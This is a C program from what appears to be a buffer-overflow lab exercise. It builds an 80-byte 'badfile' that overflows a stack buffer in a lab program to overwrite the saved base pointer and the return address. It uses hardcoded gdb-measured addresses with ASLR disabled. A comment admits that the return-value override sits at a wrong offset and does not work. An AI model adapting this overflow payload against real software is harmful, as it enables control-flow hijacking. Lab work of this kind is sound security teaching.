#include <stdio.h>
#include <string.h>

/*
 * genbadfile.c — generates "badfile", the crafted input read by stack3.c.
 *
 * Goal: lay out 80 bytes so that, after fread() copies them into fx3[38] in
 * vulnerable(), the overflow overwrites the saved base pointer and return
 * address so that vulnerable() returns directly into main(), skipping
 * ghormley() and joseph().
 *
 * All concrete offsets and addresses below are specific to ONE compiled
 * binary in ONE environment (ASLR disabled, run inside gdb). They must be
 * re-measured for any other build — this fragility is the main lesson of the
 * lab and is discussed in docs/WRITEUP.md.
 *
 * KNOWN LIMITATION (see WRITEUP): the grader flagged that this file does not
 * correctly modify vulnerable()'s return value (n). The override below is
 * written at offset 60, but the measured location of n relative to fx3 does
 * not match that offset for this binary. The fix is to re-measure (&n - &fx3)
 * against the stack3 binary in gdb and write the override there. Left as-is
 * here to document the submission honestly; the correction is written up in
 * docs/WRITEUP.md.
 */

int main() {
    char buffer[80];   // 64 bytes to reach saved rbp + 8 bytes rbp + 8 bytes ret addr

    /* Padding up to the saved base pointer. */
    memset(buffer, 'A', 64);

    /* Attempt to force vulnerable()'s n = 1 (see KNOWN LIMITATION above). */
    int n_override = 1;
    memcpy(buffer + 60, &n_override, 4);

    /* Corrupted saved base pointer (copy of joseph()'s %rbp, from a gdb run). */
    long saved_rbp = 0x00007fffffffe020;
    memcpy(buffer + 64, &saved_rbp, 8);

    /* Corrupted return address (points back into main(), from the same run). */
    long ret_addr = 0x000055555555536c;
    memcpy(buffer + 72, &ret_addr, 8);

    FILE *fd = fopen("badfile", "wb");
    fwrite(buffer, sizeof(char), 80, fd);
    fclose(fd);

    printf("badfile created (80 bytes)\n");
    return 0;
}
